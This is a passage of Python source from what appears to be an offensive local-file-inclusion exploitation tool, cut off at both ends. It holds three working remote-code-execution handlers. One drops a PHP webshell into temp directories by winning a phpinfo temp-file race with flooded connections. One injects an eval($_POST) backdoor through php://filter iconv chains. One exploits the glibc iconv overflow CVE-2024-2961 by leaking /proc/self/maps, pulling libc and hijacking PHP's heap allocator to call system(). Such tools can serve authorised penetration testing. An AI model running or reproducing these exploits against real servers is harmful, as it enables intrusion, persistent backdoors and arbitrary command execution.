    persistent webshell to disk, then uses that webshell for all
    subsequent commands.
    """

    SHELL_DIRS_LINUX = ['/tmp', '/dev/shm', '/var/tmp']
    SHELL_DIRS_WINDOWS = ['C:/Windows/Temp']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = None

    def setup(self):
        from lib.techniques.race_condition import RaceConditionTechnique
        from lib.target import ParsedURL

        cfg = self.config
        if cfg.suffix_ext:
            self.logger.debug(
                "phpinfo race handler: temp files have no "
                f"extension, include() appends '{cfg.suffix_ext}'")
            return False
        if not cfg.phpinfo:
            self.logger.debug("phpinfo race: no --phpinfo URL")
            return False

        rc = RaceConditionTechnique(cfg, self.client)

        if cfg.os_type == 'windows':
            shell_dirs = list(self.SHELL_DIRS_WINDOWS)
        else:
            shell_dirs = list(self.SHELL_DIRS_LINUX)

        for func_name in self._get_available_exec_funcs():
            webshell_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')
            webshell_b64 = base64.b64encode(
                webshell_code.encode()).decode()

            setup_marker = random_string()

            for shell_dir in shell_dirs:
                self._shell_name = (
                    f'bttea_os_{random_string()}.php')
                shell_path = f'{shell_dir}/{self._shell_name}'
                self.logger.debug(
                    f"writing webshell to {shell_path} via "
                    f"phpinfo race ({func_name})")

                dropper = (
                    f'<?php '
                    f'file_put_contents("{shell_path}",'
                    f'base64_decode("{webshell_b64}"));'
                    f'echo "{setup_marker}";'
                    f'?>')

                parsed = ParsedURL(cfg.phpinfo)
                raw = cfg.phpinfo_req
                extra_post = (raw.get('data', '')
                              if raw else '')
                boundary = f'BTteaLFI{random_string()}'
                body = rc._build_phpinfo_multipart(
                    boundary, dropper, extra_post)
                body_bytes = body.encode()

                uri = parsed.uri
                query = parsed.query or ''
                if query:
                    uri += '?' + query
                header_padding = rc.HEADER_PADDING
                pad = ('A' * header_padding
                       if header_padding else '')

                cookie_line = 'PHPSESSID=bttealfi'
                if pad and cfg.os_type != 'windows':
                    cookie_line += f'; pad={pad}'
                if raw and raw.get('cookie'):
                    cookie_line = (
                        f'{raw["cookie"]}; {cookie_line}')
                elif cfg.target.cookie:
                    cookie_line = (
                        f'{cfg.target.cookie}; {cookie_line}')

                extra_hdrs = ''
                if raw:
                    for k, v in raw.get('headers', {}).items():
                        lk = k.lower()
                        if lk in ('content-type',
                                   'content-length',
                                   'host', 'cookie',
                                   'connection'):
                            continue
                        extra_hdrs += f"{k}: {v}\r\n"
                for i in range(rc.EXTRA_HEADERS):
                    extra_hdrs += f"X-Pad-{i}: {pad}\r\n"

                if pad:
                    pad_hdrs = (
                        f"Accept: {pad}\r\n"
                        f"Accept-Language: {pad}\r\n"
                        f"User-Agent: {pad}\r\n"
                        f"Pragma: {pad}\r\n"
                        f"Referer: http://{parsed.netloc}"
                        f"/{pad}\r\n"
                        f"Cache-Control: {pad}\r\n"
                        f"Accept-Charset: {pad}\r\n"
                        f"Accept-Encoding: {pad}\r\n"
                    )
                else:
                    pad_hdrs = ''

                if pad and cfg.os_type != 'windows':
                    pad_query = (
                        f"{'&' if query else '?'}pad={pad}")
                else:
                    pad_query = ''

                headers = (
                    f"POST {uri}{pad_query} "
                    f"HTTP/1.1\r\n"
                    f"Host: {parsed.netloc}\r\n"
                    f"Cookie: {cookie_line}\r\n"
                    f"{pad_hdrs}"
                    f"{extra_hdrs}"
                    f"Content-Type: multipart/form-data; "
                    f"boundary={boundary}\r\n"
                    f"Content-Length: {len(body_bytes)}\r\n"
                    f"Connection: close\r\n"
                    f"\r\n"
                )
                req_bytes = headers.encode() + body_bytes

                self.logger.debug(
                    "calibrating tmp_name offset for "
                    "dropper...")
                offset, _tmp_dir = rc._calibrate_offset(
                    parsed, req_bytes)
                if offset is None:
                    self.logger.debug(
                        "could not find tmp_name in "
                        "phpinfo response")
                    return False

                won = self._race_dropper(
                    rc, parsed, req_bytes, offset,
                    setup_marker, dropper)
                if won == 'Q':
                    return False
                if not won:
                    continue

                self._shell_real_path = shell_path
                self._shell_path = self._lfi_path(shell_path)
                test_marker = random_string()
                output = self.execute(
                    f'echo {test_marker}')
                if output and test_marker in output:
                    self._exec_func = func_name
                    self.logger.info(
                        f"phpinfo race webshell using "
                        f"{func_name}()", bold=True)
                    return True
                self._shell_path = None
                self._shell_real_path = None

        self.logger.debug(
            "failed to write persistent webshell via "
            "phpinfo race")
        return False

    def _race_dropper(self, rc, parsed, req_bytes, offset, marker,
                       php_code=''):
        cfg = self.config
        max_attempts = cfg.race_count
        max_conc = rc.RACE_CONCURRENCY
        if cfg.os_type == 'windows':
            max_conc = 1
        concurrency = min(max_conc, max_attempts)
        found = threading.Event()
        read_only_flag = threading.Event()
        result_holder = [None]
        attempt_counter = [0]
        counter_lock = threading.Lock()

        def worker():
            while not found.is_set() and not read_only_flag.is_set():
                with counter_lock:
                    cur = attempt_counter[0] = attempt_counter[0] + 1
                    if cur > max_attempts:
                        return
                if cur % 50 == 1:
                    self.logger.debug(
                        f"phpinfo dropper race: "
                        f"{cur}/{max_attempts} attempts...")
                r = self._race_once(
                    rc, parsed, req_bytes, offset, marker,
                    php_code, read_only_flag)
                if r == 'Q':
                    found.set()
                    result_holder[0] = 'Q'
                    return
                if r:
                    found.set()
                    result_holder[0] = True
                    return

        threads = []
        for _ in range(concurrency):
            t = threading.Thread(target=worker, daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            while t.is_alive():
                t.join(timeout=2)
                if found.is_set() or read_only_flag.is_set():
                    break
            if found.is_set() or read_only_flag.is_set():
                break

        if result_holder[0] == 'Q':
            return 'Q'
        if read_only_flag.is_set():
            self.logger.info(
                "phpinfo race condition: target reads file "
                "content but does not execute PHP code "
                "(file_get_contents, not include)")
            return False
        if result_holder[0]:
            self.logger.info(
                f"phpinfo race condition: dropper delivered "
                f"(won on attempt {attempt_counter[0]})")
            return True
        return False

    def _race_once(self, rc, parsed, req_bytes, offset, marker,
                    php_code='', read_only_flag=None):
        cfg = self.config
        if cfg.os_type == 'windows':
            return self._race_once_win_scan(
                rc, parsed, req_bytes, offset, marker,
                php_code, read_only_flag)
        return self._race_once_rcvbuf(
            rc, parsed, req_bytes, offset, marker,
            php_code, read_only_flag)

    def _race_once_rcvbuf(self, rc, parsed, req_bytes, offset,
                           marker, php_code='',
                           read_only_flag=None):
        cfg = self.config
        target = cfg.target.parsed_url

        lfi_conns = []
        for _ in range(rc.LFI_THREADS):
            try:
                s = socket.create_connection(
                    (target.domain, target.port),
                    timeout=cfg.timeout)
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        try:
            phpinfo_conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=cfg.timeout)
            try:
                phpinfo_conn.setsockopt(
                    socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
            except OSError:
                pass
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            return False

        try:
            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(
                        read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = rc._find_tmp_name(data)
            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_padding(self, rc, parsed, req_bytes, offset,
                            marker, php_code='',
                            read_only_flag=None):
        """Windows padding approach for dropper race.

        Uses header padding to extend PHP execution time and
        offset-based reading.  Only ~11 connections per attempt.
        """
        cfg = self.config
        target = cfg.target.parsed_url

        lfi_conns = []
        for _ in range(rc.LFI_THREADS_FLOOD):
            try:
                s = socket.create_connection(
                    (target.domain, target.port),
                    timeout=cfg.timeout)
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        try:
            phpinfo_conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=cfg.timeout)
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            return False

        try:
            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(
                        read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = rc._find_tmp_name(data)
            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_flood(self, rc, parsed, req_bytes, offset,
                          marker, php_code='',
                          read_only_flag=None):
        """Windows flood approach for dropper race."""
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = rc.FLOOD_CONNECTIONS
        lfi_count = rc.LFI_THREADS_FLOOD

        lfi_conns = []
        for _ in range(lfi_count):
            try:
                s = socket.create_connection(
                    (target.domain, target.port),
                    timeout=cfg.timeout)
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        flood_conns = []
        for _ in range(flood_count):
            try:
                s = socket.create_connection(
                    (parsed.domain, parsed.port),
                    timeout=cfg.timeout)
                if parsed.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=parsed.domain)
                flood_conns.append(s)
            except (OSError, socket.timeout):
                pass

        try:
            phpinfo_conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=cfg.timeout)
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            for s in flood_conns:
                s.close()
            return False

        try:
            for s in flood_conns:
                try:
                    s.sendall(req_bytes)
                except OSError:
                    pass

            phpinfo_conn.sendall(req_bytes)

            data = b''
            tmp_name = None
            while len(data) < 200000:
                try:
                    chunk = phpinfo_conn.recv(65536)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk
                found = rc._find_tmp_name(data)
                if found:
                    tmp_name = found
                    break

            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_win_scan(self, rc, parsed, req_bytes, offset,
                             marker, php_code='',
                             read_only_flag=None):
        """Windows keep-alive scan approach for dropper race."""
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = rc.WIN_SCAN_FLOOD
        lfi_sockets = rc.WIN_SCAN_LFI_SOCKETS
        names_per_socket = rc.WIN_SCAN_NAMES_PER_SOCKET

        # calibrate
        cal_conn = None
        try:
            cal_conn = socket.create_connection(
                (parsed.domain, parsed.port), timeout=cfg.timeout)
            if parsed.protocol == 'https':
                cal_conn = SSL_CONTEXT.wrap_socket(
                    cal_conn, server_hostname=parsed.domain)
            cal_conn.sendall(req_bytes)
            cal_data = b''
            while True:
                chunk = cal_conn.recv(8192)
                if not chunk:
                    break
                cal_data += chunk
        except (OSError, socket.timeout):
            return False
        finally:
            if cal_conn:
                try:
                    cal_conn.close()
                except OSError:
                    pass

        cal_tmp = rc._find_tmp_name(cal_data)
        if not cal_tmp:
            return False
        m = re.search(r'php([0-9A-Fa-f]+)\.tmp', cal_tmp)
        if not m:
            return False
        base_hex = int(m.group(1), 16)
        tmp_dir = cal_tmp.rsplit('/', 1)[0] if '/' in cal_tmp else 'C:/xampp/tmp'

        flood_conns = []
        try:
            for _ in range(flood_count):
                try:
                    s = socket.create_connection(
                        (parsed.domain, parsed.port),
                        timeout=cfg.timeout)
                    if parsed.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=parsed.domain)
                    s.sendall(req_bytes)
                    flood_conns.append(s)
                except (OSError, socket.timeout):
                    pass

            scan_start = (base_hex + 20) & 0xFFFF
            win_event = threading.Event()
            marker_b = marker.encode()
            php_tag_b = php_code.encode() if php_code else b''

            def _read_one_response(s):
                """Read one HTTP response on a keep-alive socket."""
                hdr_buf = b''
                while b'\r\n\r\n' not in hdr_buf:
                    chunk = s.recv(4096)
                    if not chunk:
                        return None
                    hdr_buf += chunk
                hdr_end = hdr_buf.index(b'\r\n\r\n') + 4
                body_start = hdr_buf[hdr_end:]
                cl = 0
                for line in hdr_buf[:hdr_end].split(b'\r\n'):
                    if line.lower().startswith(b'content-length:'):
                        cl = int(line.split(b':', 1)[1].strip())
                        break
                body = body_start
                while len(body) < cl:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    body += chunk
                return body

            def scan_worker(start, count):
                if win_event.is_set():
                    return
                try:
                    s = socket.create_connection(
                        (target.domain, target.port), timeout=8)
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except (OSError, socket.timeout):
                    return
                try:
                    for i in range(count):
                        if win_event.is_set():
                            break
                        val = (start + i) & 0xFFFF
                        name = f'{tmp_dir}/php{val:04X}.tmp'
                        lfi_req = rc._build_lfi_request(
                            name, self.parts, self.inject_idx,
                            self.finding.http_method)
                        lfi_req = lfi_req.replace(
                            b'Connection: close',
                            b'Connection: keep-alive')
                        try:
                            s.sendall(lfi_req)
                            body = _read_one_response(s)
                            if body is None:
                                break
                            if marker_b in body:
                                if php_tag_b and php_tag_b in body:
                                    if read_only_flag is not None:
                                        read_only_flag.set()
                                    return
                                win_event.set()
                                return
                        except (OSError, socket.timeout):
                            break
                finally:
                    try:
                        s.close()
                    except OSError:
                        pass

            threads = []
            for t in range(lfi_sockets):
                t_start = (scan_start + t * names_per_socket) & 0xFFFF
                th = threading.Thread(
                    target=scan_worker,
                    args=(t_start, names_per_socket),
                    daemon=True)
                th.start()
                threads.append(th)

            for th in threads:
                th.join(timeout=15)

            return win_event.is_set()

        except KeyboardInterrupt:
            return 'Q'
        finally:
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _check_lfi(self, conns, lfi_req, marker,
                    php_code='', read_only_flag=None):
        found = threading.Event()
        marker_b = marker.encode()
        php_tag_b = php_code.encode() if php_code else b''

        def worker(sock):
            if found.is_set():
                return
            try:
                sock.settimeout(3)
                sock.sendall(lfi_req)
                data = b''
                while len(data) < 65536:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                    if marker_b in data:
                        if php_tag_b and php_tag_b in data:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        found.set()
                        return
            except (OSError, socket.timeout):
                pass

        threads = []
        for sock in conns:
            t = threading.Thread(target=worker, args=(sock,),
                                 daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=5)
        return found.is_set()

    def cleanup(self):
        if self._shell_real_path:
            self.logger.debug(
                f"removing webshell at {self._shell_real_path}")
            self.execute(f'rm -f {self._shell_real_path}')

    def execute(self, cmd):
        if not self._shell_path:
            return None
        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# php://filter iconv chain RCE handler
# ======================================================================

class PhpFilterHandler(BaseRceHandler):
    """RCE via php://filter iconv chain prepend.

    When the target's ``include()`` or ``require()`` executes the
    content (not just reads it), we can prepend PHP code via iconv
    chain and pass commands through POST parameters.

    The iconv chain is kept as short as possible::

        <?php eval($_POST[N]);?>

    Exec logic, output markers, and the actual command are all sent
    via POST — two randomly-keyed parameters per request:

    - ``POST[N]`` = PHP code with ``chr()``-based markers (quote-free)
    - ``POST[M]`` = hex-encoded shell command

    Both N and M are random integers in 100-999 to avoid collisions
    with the target application's own parameters.  This avoids long
    iconv chains (which can corrupt on Windows/old PHP) and
    quote-escaping issues (magic_quotes, WAF).
    """

    EXEC_FUNCS = ['passthru', 'system', 'shell_exec', 'exec',
                   'popen', 'proc_open']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._filter_chain = None
        self._is_executable = None
        self._exec_func = None
        self._eval_key = None
        self._cmd_key = None
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrap_target)

    def setup(self):
        self._is_executable = self._test_executable()
        if not self._is_executable:
            self.logger.info(
                "php://filter is read-only (not executable)")
            return False

        self.logger.info(
            "php://filter is executable — building iconv chain "
            "for os-shell", bold=True)

        if not self._build_eval_chain():
            self.logger.warning(
                'failed to build eval iconv chain')
            return False

        for func_name in self.EXEC_FUNCS:
            test_marker = random_string()
            output = self._exec_with(
                func_name, f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'using {func_name}() via eval iconv chain',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: test failed (likely disabled)')

        self.logger.warning(
            'all exec functions appear disabled')
        self._filter_chain = None
        return False

    def execute(self, cmd):
        if not self._filter_chain or not self._exec_func:
            return None
        return self._exec_with(self._exec_func, cmd)

    def _test_executable(self):
        """Test if php://filter content gets PHP-parsed."""
        from lib.php_wrapper import build_iconv_chain

        exec_marker = random_string()
        php_code = f'<?php echo "{exec_marker}";; //'
        assert len(php_code) == 24

        try:
            chain = build_iconv_chain(php_code)
        except Exception as e:
            self.logger.debug(f"iconv chain build failed: {e}")
            return False

        payload = chain + self._wrapper_target
        resp = self._send_lfi(payload)

        if resp == 'Q' or resp is None:
            return False

        body = resp.body
        if exec_marker in body and '<?php' not in body:
            return True

        return False

    def _build_eval_chain(self):
        """Build the shortest possible eval iconv chain.

        Tries ``<?php eval($_POST[N]);?>`` with random keys in
        100-999 and trailing-space padding until a base64-safe
        variant is found.
        """
        from lib.php_wrapper import build_iconv_chain

        for _ in range(900):
            key = random.randint(100, 999)
            for pad in range(20):
                sp = ' ' * pad
                php_code = (
                    f'<?php eval($_POST[{key}]);{sp}?>')
                b64 = base64.b64encode(
                    php_code.encode()).decode().rstrip('=')
                if '+' in b64 or '/' in b64:
                    continue
                try:
                    chain = build_iconv_chain(php_code)
                except Exception:
                    continue
                self._filter_chain = chain
                self._eval_key = str(key)
                cmd_key = key
                while cmd_key == key:
                    cmd_key = random.randint(100, 999)
                self._cmd_key = str(cmd_key)
                self.logger.debug(
                    f'eval chain built (eval_key={key}, '
                    f'cmd_key={self._cmd_key}, pad={pad})')
                return True

        self.logger.debug(
            'eval chain: no safe base64 for any key')
        return False

    def _exec_with(self, func_name, cmd):
        """Run *cmd* through eval($_POST[N]) with the given function.

        POST[eval_key] = quote-free PHP (markers via ``chr()``)
        POST[cmd_key]  = hex-encoded shell command
        """
        from urllib.parse import quote

        pre = self._chr_expr(self.prefix_marker)
        suf = self._chr_expr(self.suffix_marker)
        k = self._cmd_key

        cmd_expr = f'hex2bin($_POST[{k}])'
        exec_part = self._php_exec_code(func_name, cmd_expr)

        eval_code = f'echo {pre};{exec_part};echo {suf};die;'
        cmd_hex = cmd.encode().hex()
        post_param = (
            f'{self._eval_key}={quote(eval_code)}'
            f'&{self._cmd_key}={cmd_hex}')

        payload = self._filter_chain + self._wrapper_target
        full_payload = (self.config.prefix + payload
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            orig_post = self.config.target.post_data.replace('*', '')
            if orig_post:
                full_post = f'{orig_post}&{post_param}'
                extra = {}
            else:
                full_post = post_param
                extra = {'Content-Type':
                         'application/x-www-form-urlencoded'}
            resp = self.client.send_request(
                url_override=test_case,
                method_override='POST',
                post_override=full_post,
                extra_headers=extra)
        else:
            post_body = f'{test_case}&{post_param}'
            resp = self.client.send_request(
                post_override=post_body)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    @staticmethod
    def _chr_expr(s):
        """Convert string to PHP chr() concatenation (quote-free)."""
        return '.'.join(f'chr({ord(c)})' for c in s)


# ======================================================================
# CVE-2024-2961 helpers — ELF parser & payload construction
# ======================================================================

def _p64(n):
    return struct.pack('<Q', n & 0xFFFFFFFFFFFFFFFF)


def _u64(data):
    return struct.unpack('<Q', data[:8])[0]


def _zlib_raw_compress(data):
    return zlib.compress(data, 9)[2:-4]


def _b64_encode(data):
    return base64.b64encode(data)


def _qpe(data):
    return ''.join(f'={x:02X}' for x in data).encode()


def _chunked_chunk(data, size=None):
    if size is None:
        size = len(data) + 8
    keep = len(data) + len(b'\n\n')
    hex_len = f'{len(data):x}'.rjust(size - keep, '0')
    return hex_len.encode() + b'\n' + data + b'\n'


def _compressed_bucket(data):
    return _chunked_chunk(data, 0x8000)


def _ptr_bucket(*ptrs, size=None):
    if size is not None:
        assert len(ptrs) * 8 == size
    bucket = b''.join(_p64(p) for p in ptrs)
    bucket = _qpe(bucket)
    bucket = _chunked_chunk(bucket)
    bucket = _chunked_chunk(bucket)
    bucket = _chunked_chunk(bucket)
    return _compressed_bucket(bucket)


def _random_shell_name():
    chars = string.ascii_letters
    return ''.join(random.choice(chars) for _ in range(6))


def _parse_elf_symbols(data, wanted):
    """Find symbol virtual addresses in an ELF binary (no pwntools).

    Returns ``{name: offset, ...}`` for symbols found in *wanted*.
    """
    if data[:4] != b'\x7fELF':
        return {}
    is_64 = data[4] == 2
    if not is_64:
        return {}

    e_shoff = struct.unpack_from('<Q', data, 0x28)[0]
    e_shentsize = struct.unpack_from('<H', data, 0x3A)[0]
    e_shnum = struct.unpack_from('<H', data, 0x3C)[0]

    sections = []
    for i in range(e_shnum):
        off = e_shoff + i * e_shentsize
        sh_name = struct.unpack_from('<I', data, off)[0]
        sh_type = struct.unpack_from('<I', data, off + 4)[0]
        sh_addr = struct.unpack_from('<Q', data, off + 0x10)[0]
        sh_offset = struct.unpack_from('<Q', data, off + 0x18)[0]
        sh_size = struct.unpack_from('<Q', data, off + 0x20)[0]
        sh_link = struct.unpack_from('<I', data, off + 0x28)[0]
        sh_entsize = struct.unpack_from('<Q', data, off + 0x38)[0]
        sections.append({
            'name_idx': sh_name, 'type': sh_type,
            'addr': sh_addr, 'offset': sh_offset,
            'size': sh_size, 'link': sh_link,
            'entsize': sh_entsize,
        })

    result = {}
    # SHT_DYNSYM = 11
    for sec in sections:
        if sec['type'] != 11:
            continue
        strtab = sections[sec['link']]
        str_data = data[strtab['offset']:
                        strtab['offset'] + strtab['size']]
        ent_sz = sec['entsize'] or 24
        count = sec['size'] // ent_sz
        for j in range(count):
            eo = sec['offset'] + j * ent_sz
            st_name = struct.unpack_from('<I', data, eo)[0]
            st_value = struct.unpack_from('<Q', data, eo + 8)[0]
            if st_name >= len(str_data):
                continue
            end = str_data.index(b'\x00', st_name)
            sym_name = str_data[st_name:end].decode('ascii', 'ignore')
            if sym_name in wanted:
                result[sym_name] = st_value
            if len(result) == len(wanted):
                return result
        break

    return result


# ======================================================================
# CVE-2024-2961 handler — glibc iconv buffer overflow
# ======================================================================

class Cve2024_2961Handler(BaseRceHandler):
    """RCE via CVE-2024-2961 (glibc iconv ``ISO-2022-CN-EXT`` overflow).

    When php://filter is read-only (not executable), this technique
    exploits a heap buffer overflow in glibc's iconv to corrupt
    ``zend_mm_heap`` and hijack PHP's allocator hooks to call
    ``system()``.

    Flow:
      1. Detect — confirm ``ISO-2022-CN-EXT`` charset is available.
      2. Leak  — read ``/proc/self/maps`` to find heap & libc base.
      3. Resolve — download libc binary, find ``system`` / ``malloc``
         / ``realloc`` offsets.
      4. Exploit — build heap-spray filter chain that overwrites
         ``zend_mm_heap->custom_heap`` with libc hooks, then trigger
         ``system(<write-webshell-cmd>)``.
      5. Shell — subsequent commands go through the webshell.

    If ``/proc/self/maps`` is not readable, brute-forces heap
    addresses at 2 MiB alignment.  The exploit does NOT crash the
    PHP worker permanently — a failed attempt just kills one worker,
    which is respawned automatically.
    """

    HEAP_SIZE = 2 * 1024 * 1024
    BUG = '劄'.encode('utf-8')

    # zend_mm_heap structure offsets per PHP major version
    HEAP_LAYOUTS = [
        # PHP 8.0 – 8.3+
        {'free_slot': 0x20, 'use_custom_heap': 0x140,
         'custom_heap': 0x168, 'label': 'PHP 8.x'},
    ]

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrap_target)
        self._shell_path = None
        self._shell_name = None
        self._shell_url = None
        self._web_root = None
        self._direct_pwn = False
        self._pwn_combos = []

    def setup(self):
        if not self._detect_charset():
            return False

        self.logger.info(
            'ISO-2022-CN-EXT charset available — '
            'target may be vulnerable to CVE-2024-2961', bold=True)

        return self._full_exploit()

    def execute(self, cmd):
        # Mode 1: webshell via HTTP
        if self._shell_url:
            hex_cmd = cmd.encode().hex()
            self.logger.payload(
                f'{self._shell_url} (header) X-C: {hex_cmd}')
            try:
                resp = self.client.send_request(
                    url_override=self._shell_url,
                    extra_headers={'X-C': hex_cmd},
                    method_override='GET')
            except Exception:
                resp = None
            if resp == 'Q':
                return 'Q'
            if resp is None:
                return None
            return self._extract_output(resp.body)

        # Mode 2: webshell via LFI include
        if self._shell_path:
            hex_cmd = cmd.encode().hex()
            resp = self._send_lfi(
                self._shell_path,
                extra_headers={'X-C': hex_cmd})
            if resp == 'Q':
                return 'Q'
            if resp is None:
                return None
            return self._extract_output(resp.body)

        # Mode 3: direct pwn — run command via fresh exploit each time
        if self._direct_pwn:
            return self._direct_exec(cmd)

        return None

    def _direct_exec(self, cmd):
        outfile = f'/tmp/.btlfi_{_random_shell_name()}'
        full_cmd = (f'sleep 2; {cmd} > {outfile} 2>&1; '
                    f'kill -9 $PPID')
        self.logger.payload(
            f'[CVE-2024-2961 direct exec] {cmd}')

        ok = self._run_pwn_command_raw(full_cmd)
        if not ok:
            self.logger.warning(
                'exploit failed — command may not have executed')
            return None

        time.sleep(1)
        data = self._read_remote_b64(outfile)
        self._run_pwn_command_raw(
            f'sleep 2; rm -f {outfile}; kill -9 $PPID')

        if data is None:
            self.logger.warning(
                'command executed but output could not be retrieved '
                '(blind mode)')
            return ''

        return data.decode('utf-8', 'replace')

    def _run_pwn_command(self, cmd):
        return self._run_pwn_command_raw(
            f'sleep 2; kill -9 $PPID; {cmd}')

    def _run_pwn_command_raw(self, full_cmd):
        for heap_addr, symbols in self._pwn_combos:
            for layout in self.HEAP_LAYOUTS:
                for pad in (20, 30, 40):
                    if len(full_cmd.encode()) + 1 > layout[
                            'use_custom_heap']:
                        continue
                    try:
                        path = self._build_exploit_path(
                            full_cmd, heap_addr, symbols, layout, pad)
                    except Exception:
                        continue
                    start = time.time()
                    try:
                        self._send_lfi(path, silent=True)
                    except Exception:
                        pass
                    elapsed = time.time() - start
                    if elapsed >= 1.0:
                        return True
        return False

    def cleanup(self):
        if self._shell_name and self._web_root:
            path = f'{self._web_root}/{self._shell_name}'
            self.execute(f'rm -f {path}')

    # -- detection -------------------------------------------------------

    def _detect_charset(self):
        payload = (
            f'php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT'
            f'/resource={self._wrapper_target}')

        resp = self._send_lfi(payload)
        if resp == 'Q' or resp is None:
            return False

        if resp.body and len(resp.body) > 0:
            body_lower = resp.body.lower()
            if 'unknown' in body_lower and 'charset' in body_lower:
                return False
            if 'iconv' in body_lower and 'error' in body_lower:
                return False
            return True

        return False

    # -- file read via LFI -----------------------------------------------

    def _read_remote_b64(self, path):
        """Read a remote file through LFI with base64 encoding."""
        payload = (
            f'php://filter/convert.base64-encode'
            f'/resource={path}')
        resp = self._send_lfi(payload)
        if resp == 'Q' or resp is None:
            return None
        body = resp.body or ''
        # Find the longest base64 chunk in the response
        candidates = re.findall(
            r'[A-Za-z0-9+/]{16,}={0,2}', body)
        if not candidates:
            return None
        b64_str = max(candidates, key=len)
        try:
            return base64.b64decode(b64_str)
        except Exception:
            return None

    # -- /proc/self/maps parsing -----------------------------------------

    def _get_regions(self):
        maps_data = self._read_remote_b64('/proc/self/maps')
        if maps_data is None:
            return None
        maps_text = maps_data.decode('utf-8', 'ignore')
        self.logger.debug(
            f'maps: {len(maps_data)} bytes, '
            f'{maps_text.count(chr(10))} lines')
        pattern = re.compile(
            r'^([0-9a-f]+)-([0-9a-f]+)\s+([-rwx]{3}[ps])\s+'
            r'[0-9a-f]+\s+\S+\s+\d+[ \t]*(.*?)$',
            re.MULTILINE)
        regions = []
        for m in pattern.finditer(maps_text):
            start = int(m.group(1), 16)
